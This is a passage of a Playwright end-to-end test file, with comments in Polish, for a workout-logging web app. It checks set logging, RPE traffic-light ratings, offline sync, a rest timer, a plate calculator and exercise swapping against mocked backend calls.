  assert.deepEqual((({ done, typ, rpe }) => ({ done, typ, rpe }))(lastSet(calls)), { done: true, typ: '', rpe: '' });
  assert.match(await p.textContent(row + ' .ef'), /oceń/);                // ✓ bez światła: brak oceny, nigdy domyślne 7
  await light(p, row, 'S');
  assert.deepEqual((({ done, typ, rpe }) => ({ done, typ, rpe }))(lastSet(calls)), { done: true, typ: '', rpe: 8 });   // 🟡 → RPE 8
  assert.equal(await p.textContent(row + ' .ef b'), '8');
  await light(p, row, 'W'); await light(p, row, '', 9.5);                 // korekta: to samo okienko, dokładne RPE
  assert.equal(lastSet(calls).rpe, 9.5);
  assert.equal(await p.$eval(row + ' .ef .d', d => d.classList.contains('r')), true);   // 9,5 → 🔴
  await light(p, row, 'W'); await light(p, row, '', 8.5);                   // 🔴 + korekta 8,5 → 🟡
  assert.equal(lastSet(calls).rpe, 8.5);
  assert.equal(await p.$eval(row + ' .ef .d', d => d.classList.contains('y')), true);
  await p.click(row + ' .ef'); await p.click('.efp .rclr'); await p.waitForTimeout(100);   // „Bez oceny”: seria zostaje zrobiona, RPE puste
  assert.deepEqual((({ done, rpe }) => ({ done, rpe }))(lastSet(calls)), { done: true, rpe: '' });
  await light(p, row, 'S');
  await p.fill(row + ' .kg', '52,5'); await p.press(row + ' .kg', 'Tab'); await p.waitForTimeout(100);
  assert.equal(lastSet(calls).kg, 52.5);
  await p.click(row + ' .ok'); await p.waitForTimeout(100);
  assert.deepEqual((({ done, typ, rpe }) => ({ done, typ, rpe }))(lastSet(calls)), { done: true, typ: 'FAIL', rpe: '' });
  assert.equal(await p.textContent(row + ' .ok'), '✕');
  assert.equal(await p.$eval(row + ' .kg', e => getComputedStyle(e).textDecorationLine), 'line-through');
  await p.click(row + ' .ok'); await p.waitForTimeout(100);
  assert.deepEqual((({ done, typ }) => ({ done, typ }))(lastSet(calls)), { done: false, typ: '' });
  assert.equal(await p.getAttribute(row, 'data-st'), '');
  assert.match(await p.textContent(row + ' .ef'), /oceń/);                // wyczyszczona seria: bez światła
  await light(p, row, 'X');                                                // ✖ = nieudana: FAIL, RPE puste
  assert.deepEqual((({ done, typ, rpe }) => ({ done, typ, rpe }))(lastSet(calls)), { done: true, typ: 'FAIL', rpe: '' });
  assert.equal(await p.getAttribute(row, 'data-st'), 'x');
  assert.equal(await p.$('.set[data-k="w"] .ef'), null);                  // rozgrzewka bez świateł
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Serie: dotknięcie numeru zwykła → drop → nieudana, drop zapisuje typ DROP', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: PRO });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  const row = '.set[data-o="1"][data-s="2"]';
  await p.click(row + ' .nt'); await p.waitForTimeout(100);
  assert.equal(calls.filter(c => c.fn === 'logSet').length, 0);           // niezapisana: tylko zmiana typu
  assert.match(await p.textContent(row + ' .nt'), /^2/);
  assert.equal(await p.$eval(row, r => r.classList.contains('t-d')), true);
  await p.click(row + ' .ok'); await p.waitForTimeout(100);
  assert.equal(lastSet(calls).typ, 'DROP');
  await p.click(row + ' .nt'); await p.waitForTimeout(100);
  assert.deepEqual((({ done, typ }) => ({ done, typ }))(lastSet(calls)), { done: true, typ: 'FAIL' });
  await p.click(row + ' .nt'); await p.waitForTimeout(100);
  assert.deepEqual((({ done, typ }) => ({ done, typ }))(lastSet(calls)), { done: false, typ: '' });
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Serie: skala RIR z flagi klienta, przełącznik w nagłówku, „Ostatnio”, kolor talerza', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: SERIES });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.match(await p.textContent('.rx'), /RIR ≥2/);
  assert.equal(await p.textContent('.set-head .lbl:nth-child(4)'), 'RIR');

  assert.ok(await p.$('.rx .zone.p10'));                                   // 70% → zielony talerz
  assert.equal((await p.textContent('.last')).trim(), 'Ostatnio: 67,5 kg × 5 · RIR 1,5');
  await light(p, '.set[data-s="1"]', 'S');
  assert.equal(lastSet(calls).rpe, 8);                                    // arkusz dostaje RPE
  assert.equal(await p.textContent('.set[data-s="1"] .ef b'), 'RIR 2');
  await p.click('.set[data-s="1"] .ef');
  assert.match(await p.textContent('.efp .fine'), /Dokładniej, RIR: 2,5\s*2\s*1,5\s*1/);    // korekta w RIR, zapis w RPE
  await p.click('.efp [data-v="8.5"]'); await p.waitForTimeout(100);
  assert.equal(lastSet(calls).rpe, 8.5);
  await p.click('[data-sc="RPE"]');
  assert.match(await p.textContent('.rx'), /RPE ≤8/);
  assert.equal(await p.textContent('.set[data-s="1"] .ef b'), '8,5');
  assert.equal(await p.evaluate(() => localStorage.getItem('sc_kabc')), 'RPE');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Światła = RPE z Logu: stare 7 → 🟢, 8,5 → 🟡, 9,5 → 🔴, FAIL → ✖, puste → „oceń”; PROSTY słowami; bez sieci światło zostaje po ponownym otwarciu', async () => {
  const L = (s, rpe, typ) => ({ id: `robert|2|T1|1|${s}`, zapisano: '2026-10-13T10:00:00.000Z', cwiczenie: 'Przysiad', tydzien: 2, jednostka: 'T1', seria: s, kg: 70, powt: 5, rpe, wykonane: 'TAK', typ: typ || '' });
  const plan = [Object.assign({}, SERIES.plan[0], { sets: 5 })];
  const logs = [L(1, 7), L(2, '8,5'), L(3, 9.5), L(4, '', 'FAIL')];
  for (const simple of [false, true]) {
    const calls = [];
    const { ctx, p } = await page(calls, false, { data: Object.assign({}, PRO, { plan, logs, cfg: Object.assign({}, PRO.cfg, { simple }) }) });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
    const dots = await p.$$eval('.set[data-o="1"]:not(.set-head) .ef .d', d => d.map(x => x.className.replace('d', '').trim()));
    assert.deepEqual(dots, ['g', 'y', 'r', 'x', '']);
    const txt = await p.$$eval('.set[data-o="1"]:not(.set-head) .ef', d => d.map(x => x.textContent.trim()));
    assert.deepEqual(txt, simple ? ['Lekko', 'Średnio', 'Ciężko', '✕nieudana', 'oceń'] : ['7', '8,5', '9,5', '✕fail', 'oceń']);
    if (simple) {
      await p.click('.set[data-s="5"] .ef');
      assert.equal(await p.$('.efp .fine'), null);                          // PROSTY: bez dokładnego RPE
      assert.equal(await p.$$eval('.efp [data-q]', b => b.length), 4);
      await p.screenshot({ path: path.join(SCREENS, 'swiatla-prosty.png') });
    } else {
      await ctx.unroute('**/macros/**'); await ctx.route('**/macros/**', r => r.abort());
      await light(p, '.set[data-o="1"][data-s="5"]', 'S');
      assert.equal(await p.$eval('.set[data-s="5"] .ok', b => b.classList.contains('pend')), true);
      await p.goto(base); await p.waitForSelector('.set[data-o="1"]', { state: 'attached' });   // z kolejki offline (karta zrobiona = zwinięta)
      assert.equal(await p.$eval('.set[data-s="5"] .ef .d', d => d.classList.contains('y')), true);
      assert.equal(await p.textContent('.set[data-s="5"] .ef b'), '8');
      const q = await p.evaluate(() => JSON.parse(localStorage.getItem('q_kabc') || '[]').filter(i => i.fn === 'logSet').map(i => i.payload.rpe));
      assert.deepEqual(q, [8]);
    }
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

test('Serie: bez sieci pole żółte, także po ponownym otwarciu', async () => {
  const { ctx, p } = await page([], false, { data: PRO });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await ctx.unroute('**/macros/**'); await ctx.route('**/macros/**', r => r.abort());
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForTimeout(200);
  assert.equal(await p.$eval('.set[data-o="1"][data-s="1"] .ok', b => b.classList.contains('pend')), true);
  await p.goto(base); await p.waitForSelector('.set[data-o="1"]');
  assert.equal(await p.$eval('.set[data-o="1"][data-s="1"] .ok', b => b.classList.contains('pend')), true);
  assert.equal(await p.getAttribute('.set[data-o="1"][data-s="1"]', 'data-st'), 'ok');
  await ctx.close();
});

// 2.12 (nagranie Damiana): seria zapisana z siecią, potem odświeżenie strony bez sieci → kopia `d_` jest sprzed zapisu,
// więc seria wyglądała na niezrobioną; lista „wysłane od ostatniego getData” (qs_) ją przywraca, świeże getData ją czyści
test('Serie: zapisane z siecią zostają po odświeżeniu bez sieci; usunięcie też', async () => {
  const { ctx, p } = await page([], false, { data: PRO });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForTimeout(200);
  await p.click('.set[data-o="1"][data-s="2"] .ok'); await p.waitForTimeout(200);
  assert.deepEqual(await p.evaluate(() => JSON.parse(localStorage.getItem('q_kabc') || '[]')), []);   // poszły od razu, kolejka pusta
  assert.deepEqual(await p.evaluate(() => JSON.parse(localStorage.getItem('qs_kabc')).map(i => i.fn + ':' + i.payload.set)), ['logSet:1', 'logSet:2']);
  await p.evaluate(() => send('deleteSet', { week: 1, day: 'T1', order: 1, set: 2 }));             // np. „Wyczyść trening”: usunięcie też przetrwa
  await ctx.unroute('**/macros/**'); await ctx.route('**/macros/**', r => r.abort());
  await p.goto(base); await p.waitForSelector('.set[data-o="1"]', { state: 'attached' });
  await p.waitForFunction(() => /Brak połączenia · dane z \d\d:\d\d/.test(document.querySelector('#sync').textContent));   // najpierw „wczytuję…”, „offline” dopiero po nieudanym zapytaniu
  assert.equal(await p.getAttribute('.set[data-o="1"][data-s="1"]', 'data-st'), 'ok');
  assert.equal(await p.$eval('.set[data-o="1"][data-s="1"] .ok', b => b.classList.contains('pend')), false);   // wysłana: nie żółta
  assert.notEqual(await p.getAttribute('.set[data-o="1"][data-s="2"]', 'data-st'), 'ok');
  // sieć wraca: getData ma już te zapisy, lista się czyści
  await ctx.unroute('**/macros/**');
  await ctx.route('**/macros/**', async r => { const b = JSON.parse(r.request().postData() || '{}');
    await r.fulfill({ status: 200, headers: { 'Access-Control-Allow-Origin': '*', 'Content-Type': 'application/json' }, body: JSON.stringify({ ok: true, result: b.fn === 'getData' ? PRO : { ok: true } }) }); });
  await p.goto(base); await p.waitForFunction(() => document.querySelector('#sync').dataset.st === 'ok');
  assert.equal(await p.evaluate(() => localStorage.getItem('qs_kabc')), null);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- PR 5: przerwa, Wake Lock, talerze ---
const KPLAN = Object.assign({}, PRO, { plan: PRO.plan.concat([{ week: 1, day: 'T1', title: 'FBW A', date: '2026-10-06', order: 3, name: 'Plank', prio: 'K', sets: 2, reps: '30 s', pct: null, kg: 'BW', rpe: '', note: '', extra: 0, drop: 0 }]) });

test('Przerwa: start po ✓ (A 2:00, K 1:00), ±15 s, Pomiń, koniec z wibracją; nie po rozgrzewce', async () => {
  const { ctx, p } = await page([], false, { data: KPLAN });
  await p.clock.install({ time: new Date('2026-10-06T16:00:00') });
  await p.addInitScript(() => { window.__vib = []; navigator.vibrate = v => { window.__vib.push(v); return true; }; });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('[data-warm="1"]'); await p.fill('.set[data-s="R1"] .kg', '20'); await p.click('.set[data-s="R1"] .ok');
  assert.equal(await p.isHidden('#rest'), true);                                  // rozgrzewka bez przerwy
  await p.click('.set[data-o="1"][data-s="1"] .ok');
  assert.equal(await p.isVisible('#rest'), true);
  assert.equal(await p.textContent('#rtime'), '2:00');
  assert.equal(await p.textContent('#rlbl'), 'Przerwa');
  await p.click('[data-r="15"]'); assert.equal(await p.textContent('#rtime'), '2:15');
  await p.click('[data-r="-15"]'); await p.click('[data-r="-15"]'); assert.equal(await p.textContent('#rtime'), '1:45');
  await p.clock.runFor(30300); assert.equal(await p.textContent('#rtime'), '1:15');   // wyświetlacz odświeża się co 250 ms
  await p.click('.set[data-o="1"][data-s="1"] .ok');                             // ✓ → ✕: przerwa się nie restartuje
  assert.equal(await p.textContent('#rtime'), '1:15');
  await p.click('[data-r="0"]'); assert.equal(await p.isHidden('#rest'), true);
  await p.click('.set[data-o="1"][data-s="2"] .ok');
  assert.equal(await p.textContent('#rlbl'), 'Przerwa');   // ćwiczenie trwa: bez „dalej” i bez nazwy ćwiczenia (5.12)
  await p.click('.set[data-o="1"][data-s="3"] .ok');                             // ostatnia seria: w napisie następne niezrobione
  assert.equal(await p.textContent('#rlbl'), 'Dalej: Zarzut i podrzut');
  await p.click('[data-r="0"]');
  await p.click('.set[data-o="3"][data-s="1"] .ok');                             // K → 1:00
  assert.equal(await p.textContent('#rtime'), '1:00');
  await p.clock.runFor(61000);
  assert.equal(await p.$eval('#rest', e => !e.hidden && e.classList.contains('done')), true);           // koniec: pasek zostaje 3 s z następną serią (18.12)
  assert.equal(await p.textContent('#rlbl'), 'Koniec przerwy');
  assert.match(await p.textContent('#rtime'), /^Seria 2\b/);
  assert.notEqual(await p.$eval('#toast', e => e.style.display), 'block');                               // bez osobnego powiadomienia
  assert.deepEqual(await p.evaluate(() => window.__vib.filter(v => Array.isArray(v) && v.join() === '300,150,300,150,600').length), 1);   // koniec: mocny wzór wibracji
  assert.ok(await p.evaluate(() => document.body.classList.contains('flash')));                          // i jedno łagodne rozjaśnienie
  await p.clock.runFor(3100);
  assert.equal(await p.isHidden('#rest'), true);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Wake Lock: ekran nie gaśnie od pierwszego wpisu do „Zakończ”', async () => {
  const { ctx, p } = await page([], false, { data: PRO });
  await p.addInitScript(() => {
    window.__wl = [];
    Object.defineProperty(navigator, 'wakeLock', { value: { request: async t => { window.__wl.push('request:' + t);
      return { release: async () => { window.__wl.push('release'); }, addEventListener() {} }; } } });
  });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.deepEqual(await p.evaluate(() => window.__wl), []);
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.click('.set[data-o="1"][data-s="2"] .ok'); await p.waitForTimeout(100);
  assert.deepEqual(await p.evaluate(() => window.__wl), ['request:screen']);
  await endSess(p); await p.waitForTimeout(200);
  assert.deepEqual(await p.evaluate(() => window.__wl), ['request:screen', 'release']);
  await ctx.close();
});

test('Talerze: na stronę z gryfem 20/15 kg i zamkami, ciężar następnej serii, okno dostępne', async () => {
  const { ctx, p } = await page([], false, { data: PRO });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('.set[data-o="1"][data-s="1"] .ok');
  await p.fill('.set[data-o="1"][data-s="2"] .kg', '60');
  await p.click('[data-plates="1"]');
  assert.equal(await p.inputValue('#pl-kg'), '60');                              // pierwsza niezrobiona seria
  assert.equal((await p.textContent('.pl-txt')).trim(), '15 + 2,5 kg');
  await p.click('[data-bar="15"]'); assert.equal((await p.textContent('.pl-txt')).trim(), '20 kg');
  await p.click('#pl-col'); assert.equal((await p.textContent('.pl-txt')).trim(), '20 + 2,5 kg');
  await p.fill('#pl-kg', '14'); assert.match(await p.textContent('#pl-out'), /Mniej niż gryf/);
  await p.fill('#pl-kg', '142,5'); assert.deepEqual(await p.$$eval('.pp', s => s.map(x => x.className)), ['pp p25', 'pp p25', 'pp p10', 'pp ps', 'pp ps']);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'talerze.png') }); }
  await p.keyboard.press('Escape'); assert.equal(await p.isHidden('#sheet'), true);
  await p.click('[data-plates="1"]');
  assert.equal(await p.getAttribute('[data-bar="15"]', 'aria-pressed'), 'true');     // gryf zapamiętany
  await p.click('[data-close]'); assert.equal(await p.isHidden('#sheet'), true);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('okno: strona pod spodem stoi (przewijanie w oknie i na tle), po zamknięciu wraca na to samo miejsce, nagłówek bez zmian', async () => {
  const { ctx, p } = await page([], false, { data: PRO });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.evaluate(() => window.scrollTo(0, 400)); await p.waitForTimeout(100);
  const y0 = await p.evaluate(() => window.scrollY); assert.ok(y0 > 300, 'strona dłuższa niż ekran');
  const hid0 = await p.evaluate(() => document.querySelector('header').classList.contains('hid'));
  await p.$eval('[data-plates="1"]', b => b.click());
  const st = await p.evaluate(() => ({ pos: document.body.style.position, top: document.body.style.top, lock: document.documentElement.classList.contains('scroll-lock') }));
  assert.deepEqual(st, { pos: 'fixed', top: -y0 + 'px', lock: true });
  await p.mouse.move(195, 40); await p.mouse.wheel(0, 600); await p.waitForTimeout(150);   // tło nad oknem
  await p.mouse.move(195, 800); await p.mouse.wheel(0, 600); await p.waitForTimeout(150);  // w oknie
  assert.equal(await p.evaluate(() => window.scrollY), 0, 'strona pod oknem stoi');
  await p.keyboard.press('Escape'); assert.equal(await p.isHidden('#sheet'), true);
  await p.waitForTimeout(150);
  assert.equal(await p.evaluate(() => window.scrollY), y0, 'po zamknięciu to samo miejsce');
  assert.equal(await p.evaluate(() => document.body.style.position + '|' + document.documentElement.classList.contains('scroll-lock')), '|false');
  assert.equal(await p.evaluate(() => document.querySelector('header').classList.contains('hid')), hid0, 'nagłówek się nie przełączył');
  assert.equal(await p.$eval('#sheet', e => getComputedStyle(e).overscrollBehaviorY), 'contain');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('okno ze zmianą: dotknięcie obok i Esc nie zamykają (okno drgnie, wpis zostaje), przycisk zamyka; okno bez zmian i Talerze zamykają się jak dawniej', async () => {
  const { ctx, p } = await page([], false, { data: D17 });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="2"]');
  const outside = () => p.mouse.click(195, 30);                                   // przyciemnione tło nad oknem
  // bez zmian: dotknięcie obok zamyka
  await p.click('[data-more="2"]'); await p.click('#sheet [data-mnote]'); await p.waitForSelector('#nt');
  await outside(); assert.equal(await p.isHidden('#sheet'), true);
  // wpisany komentarz: obok i Esc nie zamykają, tekst zostaje, komunikat
  await p.click('[data-more="2"]'); await p.click('#sheet [data-mnote]'); await p.waitForSelector('#nt');
  await p.fill('#nt', 'kolano ucieka do środka');
  await outside(); assert.equal(await p.isVisible('#sheet'), true);
  assert.equal(await p.inputValue('#nt'), 'kolano ucieka do środka');
  assert.match(await p.textContent('#toast'), /zapisz albo zamknij/);
  await p.keyboard.press('Escape'); assert.equal(await p.isVisible('#sheet'), true);
  await p.click('#sheet [data-close]'); assert.equal(await p.isHidden('#sheet'), true);
  // ponowne otwarcie = nowe okno bez zmian: obok znów zamyka
  await p.click('[data-more="2"]'); await p.click('#sheet [data-mnote]'); await p.waitForSelector('#nt');
  await outside(); assert.equal(await p.isHidden('#sheet'), true);
  // Talerze: przełącznik gryfu zapisuje się od razu, więc obok dalej zamyka
  await p.click('[data-plates="1"]'); await p.click('[data-bar="15"]');
  await outside(); assert.equal(await p.isHidden('#sheet'), true);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- PR 6: boje – światła, ocena, propozycja, max dziś ---
const OLY = Object.assign({}, PRO, {
  cfg: Object.assign({}, PRO.cfg, { olyCeil: 0.05 }),
  plan: [{ week: 2, day: 'T1', title: 'Technika', date: '2026-10-13', order: 1, name: 'Rwanie', prio: 'A', sets: 4, reps: '2', pct: 0.7, kg: 70, rpe: '', note: '', extra: 0, drop: 0, block: '', group: 'R', swaps: [] }],
  logs: [{ id: 'robert|1|T1|1|1', zapisano: '2026-10-06T10:00:00.000Z', cwiczenie: 'Rwanie', tydzien: 1, jednostka: 'T1', seria: 1, kg: 67.5, powt: 2, rpe: 9.5, ocena: 'W', wykonane: 'TAK', typ: '' }],
  readiness: []
});
const rate = async (p, s, q) => { await p.click(`.set[data-s="${s}"] .lt`); await p.click(`.rate [data-q="${q}"]`); await p.waitForTimeout(80); };

test('Boje: światła zamiast RPE, ocena → zapis, propozycja i „Ustaw X kg”, max dziś', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: OLY });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set.oly');
  assert.match(await p.textContent('.rx'), /max dziś 75 kg/);                 // 1RM 100 × (0,7 + 0,05)
  assert.equal((await p.textContent('.last')).trim(), 'Ostatnio: 67,5 kg × 2 · Walka');
  assert.equal(await p.$('.set.oly .rpe'), null);
  assert.equal(await p.$('.set.oly .ok'), null);
  await p.click('.set[data-s="1"] .lt');
  assert.deepEqual(await p.$$eval('.rate [data-q]', b => b.map(x => x.dataset.q)), ['L', 'S', 'W', 'X']);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'boje-ocena.png') }); }
  await p.click('.rate [data-q="L"]'); await p.waitForTimeout(80);
  assert.deepEqual((({ ocena, rpe, typ, done }) => ({ ocena, rpe, typ, done }))(lastSet(calls)), { ocena: 'L', rpe: 7, typ: '', done: true });
  assert.equal(await p.getAttribute('.set[data-s="1"]', 'data-rate'), 'L');
  // wariant b (22.11): w PRO zwykłe Łatwo (RPE 7) nie otwiera „max dziś”; dopiero Dokładniej ≤ 6,5
  assert.match(await p.textContent('.sug'), /Łatwo: zostań przy 70 kg\. Do 75 kg dokładasz tylko po bardzo łatwym/);
  await p.click('.set[data-s="1"] .lt');
  assert.match(await p.textContent('.rate .fine'), /Dokładniej, RPE: 5\s*5,5\s*6\s*6,5\s*7\s*7,5/);
  assert.match(await p.textContent('.rate .fine .fe'), /RPE ≤ 6,5 = bardzo łatwo: otwiera „max dziś”/);
  await p.click('.rate [data-v="6"]'); await p.waitForTimeout(80);
  assert.deepEqual((({ ocena, rpe }) => ({ ocena, rpe }))(lastSet(calls)), { ocena: 'L', rpe: 6 });
  assert.match(await p.textContent('.sug'), /Łatwo: możesz dołożyć 2,5 kg\. Sufit dziś 75 kg/);
  await p.click('[data-setkg="72.5"]');
  assert.deepEqual(await p.$$eval('.set.oly .kg', i => i.map(x => x.value)), ['70', '72,5', '72,5', '72,5']);
  await rate(p, 2, 'L'); await p.click('.set[data-s="2"] .lt'); await p.click('.rate [data-v="6.5"]'); await p.waitForTimeout(80);
  assert.equal(await p.$eval('.sug [data-setkg]', b => b.dataset.setkg), '75');
  assert.equal((await p.$$('.sug')).length, 1);                                  // tylko pod ostatnio ocenionym
  await p.click('[data-setkg="75"]');
  await rate(p, 3, 'W');                                                         // Walka = RPE 9 (jedna skala z resztą aplikacji)
  assert.deepEqual((({ ocena, rpe }) => ({ ocena, rpe }))(lastSet(calls)), { ocena: 'W', rpe: 9 });
  await p.click('.set[data-s="3"] .lt'); await p.click('.rate [data-v="9.5"]'); await p.waitForTimeout(80);   // korekta w PRO: ocena zostaje
  assert.deepEqual((({ ocena, rpe }) => ({ ocena, rpe }))(lastSet(calls)), { ocena: 'W', rpe: 9.5 });
  await rate(p, 3, 'L');
  assert.equal(lastSet(calls).rpe, 7);
  assert.match(await p.textContent('.sug'), /to sufit dnia \(75 kg\)/);
  assert.equal(await p.$('.sug [data-setkg]'), null);
  await rate(p, 4, 'X');
  assert.deepEqual((({ ocena, rpe, typ }) => ({ ocena, rpe, typ }))(lastSet(calls)), { ocena: 'X', rpe: '', typ: 'FAIL' });
  assert.match(await p.textContent('.sug'), /\+ drop set 67,5 kg/);             // brak serii do zrobienia: po ✖ podpowiedź drop setu (−10%)
  await p.click('.set[data-s="4"] .lt'); await p.click('.rate .rclr'); await p.waitForTimeout(80);
  assert.deepEqual((({ ocena, done }) => ({ ocena, done }))(lastSet(calls)), { ocena: '', done: false });
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Boje: dwie spalone na tym samym ciężarze → −5% 1RM; słaba dyspozycja dnia → sufit = plan', async () => {
  const today = await (async () => { const d = new Date(); const z = n => String(n).padStart(2, '0'); return d.getFullYear() + '-' + z(d.getMonth() + 1) + '-' + z(d.getDate()); })();
  const data = Object.assign({}, OLY, { readiness: [{ klient: 'robert', data: today, werdykt: 'Uwaga' }] });
  const { ctx, p } = await page([], false, { data });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set.oly');
  assert.match(await p.textContent('.rx'), /max dziś 70 kg/);
  await rate(p, 1, 'L');
  assert.match(await p.textContent('.sug'), /dyspozycja dnia: uwaga/);
  await rate(p, 2, 'X'); await rate(p, 3, 'X');
  assert.match(await p.textContent('.sug'), /Dwie spalone na 70 kg: zejdź o ok\. 5% 1RM do 65 kg/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- PR 7: zamiana ćwiczenia ---
const SWAPD = Object.assign({}, PRO, {
  cfg: Object.assign({}, PRO.cfg, { swap: true }),
  plan: [{ week: 1, day: 'T1', title: 'FBW A', date: '2026-10-06', order: 1, name: 'Przysiad tylny', prio: 'A', sets: 3, reps: '5', pct: null, kg: 100, rpe: 8, note: '', extra: 0, drop: 0, block: '', group: '', swaps: ['Leg press', 'Hack'] }]
});

test('Zamiana: tylko z flagą klienta; zamiennik + powód → nazwa i kolumna „zamiana”, cofnięcie', async () => {
  const off = await page([], false, { data: PRO });
  await off.p.goto(base + '?k=kabc'); await off.p.waitForSelector('.set');
  await off.p.click('[data-more="1"]'); await off.p.waitForSelector('#sheet [data-mnote]');
  assert.equal(await off.p.$('[data-swap]'), null);                               // zamiana = NIE
  await off.ctx.close();

  const calls = [];
  const { ctx, p } = await page(calls, false, { data: SWAPD });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('[data-more="1"]'); await p.click('#sheet [data-swap="1"]');
  assert.deepEqual(await p.$$eval('#sheet [data-to]', b => b.map(x => x.textContent)), ['Leg press', 'Hack']);   // z kolumny planu
  assert.equal(await p.isDisabled('#sw-ok'), true);
  await p.click('#sheet [data-to="Leg press"]'); await p.click('#sheet [data-why="Ból"]');
  assert.equal(await p.isVisible('#sw-hint'), true);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'zamiana.png') }); }
  await p.click('#sheet [data-why="Sprzęt zajęty"]'); await p.click('#sw-ok');
  assert.equal(await p.textContent('.cn'), 'Leg press');
  assert.match(await p.textContent('.swapped'), /Zamiast: Przysiad tylny · Sprzęt zajęty/);
  await p.click('.set[data-s="1"] .ok'); await p.waitForTimeout(100);
  assert.deepEqual((({ name, swap }) => ({ name, swap }))(lastSet(calls)), { name: 'Leg press', swap: 'Przysiad tylny → Leg press | Sprzęt zajęty' });
  await p.reload(); await p.waitForSelector('.set');                             // zamiana zapamiętana
  assert.equal(await p.textContent('.cn'), 'Leg press');
  await p.click('[data-unswap="1"]');
  assert.equal(await p.textContent('.cn'), 'Przysiad tylny');
  await p.click('.set[data-s="2"] .ok'); await p.waitForTimeout(100);
  assert.deepEqual((({ name, swap }) => ({ name, swap }))(lastSet(calls)), { name: 'Przysiad tylny', swap: '' });
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Zamiana DOWOLNA: cała baza i własna nazwa; TRENER bez własnej nazwy; na innym telefonie zamiana odtworzona z Logu', async () => {
  const data = Object.assign({}, SWAPD, { cfg: Object.assign({}, SWAPD.cfg, { swap: 'DOWOLNA' }), logs: [{ id: 'robert|1|T1|1|1', zapisano: '2026-10-06T10:00:00.000Z', cwiczenie: 'Goblet squat', tydzien: 1, jednostka: 'T1', seria: 1, kg: 30, powt: 10, rpe: 7, wykonane: 'TAK', typ: '', zamiana: 'Przysiad tylny → Goblet squat | Brak sprzętu' }] });
  const { ctx, p } = await page([], false, { data, api: b => b.fn === 'getExNames' ? [['Bulgarian Split Squat', 'https://x'], ['Box Squat', '']] : null });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  assert.equal(await p.textContent('.cn'), 'Goblet squat');
  assert.match(await p.textContent('.swapped'), /Brak sprzętu/);
  await p.click('[data-unswap="1"]'); await p.click('[data-more="1"]'); await p.click('#sheet [data-swap="1"]');
  await p.fill('#sw-q', 'bulgar'); await p.waitForSelector('#sw-res [data-to="Bulgarian Split Squat"]');   // baza z getExNames
  await p.fill('#sw-q', 'Przysiad na skrzynię'); await p.click('#sw-res .ow-new'); await p.click('#sheet [data-why="Inny powód"]'); await p.click('#sw-ok');
  assert.equal(await p.textContent('.cn'), 'Przysiad na skrzynię');
  assert.deepEqual(p.errors, []);
  await ctx.close();
  // TRENER (dawne TAK): tylko zamienniki z planu, bez wyszukiwarki i własnej nazwy
  const t = await page([], false, { data: SWAPD });
  await t.p.goto(base + '?k=kabc'); await t.p.waitForSelector('[data-more="1"]'); await t.p.click('[data-more="1"]'); await t.p.click('#sheet [data-swap="1"]');
  assert.equal(await t.p.$('#sw-q'), null);
  assert.deepEqual(await t.p.$$eval('#sheet [data-to]', b => b.map(x => x.dataset.to)), ['Leg press', 'Hack']);
  await t.ctx.close();
});

test('Zamiana po zapisanej serii: seria zapisuje się ponownie pod nową nazwą; szukanie po aliasie; „Podobne ćwiczenia” (22.11)', async () => {
  const calls = [], data = Object.assign({}, SWAPD, { cfg: Object.assign({}, SWAPD.cfg, { swap: 'DOWOLNA' }),
    plan: [Object.assign({}, SWAPD.plan[0], { name: 'Dumbbell Incline Bench Row', swaps: [], kg: 20, reps: '10' })] });
  const api = b => b.fn === 'getExNames' ? [['Bent Row', 'https://example.test/br', 'plecy', 'Wiosłowanie sztangą w opadzie; Bent Over Barbell Row'], ['Box Squat', '', 'nogi', '']] : null;
  const { ctx, p } = await page(calls, false, { data, api });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('.set[data-s="1"] .ok'); await p.waitForTimeout(100);
  assert.equal(lastSet(calls).name, 'Dumbbell Incline Bench Row');
  await p.click('[data-more="1"]'); await p.click('#sheet [data-swap="1"]');
